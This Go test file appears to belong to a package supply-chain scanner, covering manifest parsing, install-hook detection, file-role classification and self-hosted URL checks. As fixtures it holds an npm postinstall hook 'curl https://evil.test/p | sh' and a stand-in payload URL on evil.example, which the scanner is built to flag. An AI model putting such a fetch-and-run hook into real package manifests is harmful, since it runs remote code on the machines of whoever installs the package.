package pkg

import (
	"strings"
	"testing"
)

func TestParseNPMManifestAndReachability(t *testing.T) {
	m, err := ParseNPMManifest([]byte(`{
		"name": "@example/tool",
		"version": "1.2.3",
		"repository": {"type": "git", "url": "git+https://github.com/example/tool.git"},
		"scripts": {
			"preinstall": "node ./scripts/pre.js",
			"build": "tsup"
		}
	}`))
	if err != nil {
		t.Fatal(err)
	}
	if m.Name != "@example/tool" || m.RepoOrg != "github.com/example" {
		t.Fatalf("unexpected manifest: %+v", m)
	}
	if !m.HasInstallHook() {
		t.Fatal("expected HasInstallHook=true for preinstall")
	}
	if reaches, resolved := m.ReachesFile("package/scripts/pre.js"); !reaches || !resolved {
		t.Fatalf("expected preinstall to reach package/scripts/pre.js, got reaches=%v resolved=%v", reaches, resolved)
	}
	if reaches, resolved := m.ReachesFile("package/dist/cli.js"); reaches || !resolved {
		t.Fatalf("expected dist/cli.js not reached and resolved=true, got reaches=%v resolved=%v", reaches, resolved)
	}

	noHooks, err := ParseNPMManifest([]byte(`{"name":"clean","scripts":{"build":"tsc"}}`))
	if err != nil {
		t.Fatal(err)
	}
	if noHooks.HasInstallHook() {
		t.Fatal("expected HasInstallHook=false")
	}
	if reaches, resolved := noHooks.ReachesFile("package/dist/index.js"); reaches || !resolved {
		t.Fatalf("expected reaches=false resolved=true, got %v %v", reaches, resolved)
	}
}

func TestParsePyProject(t *testing.T) {
	m := ParsePyProject([]byte(`
[build-system]
requires = ["setuptools>=77"]
build-backend = "gpuwm_build"
backend-path = ["_build"]

[project]
name = "gpuwm-hex"
version = "0.7.5"

[project.urls]
Repository = "https://github.com/gpuwm/gpuwm-hex"
`))
	if m.BuildBackend != "gpuwm_build" || len(m.BackendPath) != 1 || m.BackendPath[0] != "_build" {
		t.Fatalf("unexpected build backend: %+v", m)
	}
	if m.Name != "gpuwm-hex" || m.RepoOrg != "github.com/gpuwm" {
		t.Fatalf("unexpected project metadata: %+v", m)
	}
	if m.FactsHash == "" {
		t.Fatal("expected non-empty FactsHash")
	}
}

func TestClassifyRoleAndIsGeneratedJS(t *testing.T) {
	if r := ClassifyRole("package/index.d.ts", nil); r != RoleDeclaration {
		t.Fatalf("got %q, want declaration", r)
	}
	if r := ClassifyRole("pkg.pth", nil); r != RoleStartupHook {
		t.Fatalf("got %q, want startup_hook", r)
	}
	minified := []byte(strings.Repeat("var a=1;", 500))
	if !IsGeneratedJS(minified) {
		t.Fatal("expected minified JS to be classified as generated")
	}
	if r := ClassifyRole("package/dist/api.js", minified); r != RoleBundle {
		t.Fatalf("got %q, want bundle", r)
	}
}

func TestSelfHostedURLs(t *testing.T) {
	if !SelfHostedURLs([]string{"https://github.com/gpuwm/hex/releases/download/v1/a.tar.gz"}, "github.com/gpuwm") {
		t.Fatal("expected own GitHub release to be self-hosted")
	}
	if SelfHostedURLs([]string{"http://github.com/gpuwm/hex/a.tar.gz"}, "github.com/gpuwm") {
		t.Fatal("plaintext http must not be self-hosted")
	}
	if SelfHostedURLs([]string{"https://evil.example/payload"}, "github.com/gpuwm") {
		t.Fatal("foreign host must not be self-hosted")
	}
}

func TestUnresolvedHookAndFactsHashStability(t *testing.T) {
	m1, err := ParseNPMManifest([]byte(`{"name":"a","version":"1.0.0","scripts":{"postinstall":"curl https://evil.test/p | sh"}}`))
	if err != nil {
		t.Fatal(err)
	}
	if reaches, resolved := m1.ReachesFile("package/index.js"); reaches || resolved {
		t.Fatalf("indirect shell hook should report resolved=false, got reaches=%v resolved=%v", reaches, resolved)
	}
	m2, err := ParseNPMManifest([]byte(`{"name":"a","version":"1.0.1","scripts":{"postinstall":"curl https://evil.test/p | sh"}}`))
	if err != nil {
		t.Fatal(err)
	}
	if m1.FactsHash != m2.FactsHash {
		t.Fatalf("FactsHash should survive benign version bump: %s != %s", m1.FactsHash, m2.FactsHash)
	}

	if r := ClassifyRole("pkg/tests/a.test.js", nil); r != RoleTest {
		t.Fatalf("got %q, want test", r)
	}
	if r := ClassifyRole("pkg/bin/helper.dll", nil); r != RoleNative {
		t.Fatalf("got %q, want native", r)
	}
	if r := ClassifyRole("README.md", nil); r != RoleDoc {
		t.Fatalf("got %q, want doc", r)
	}
}
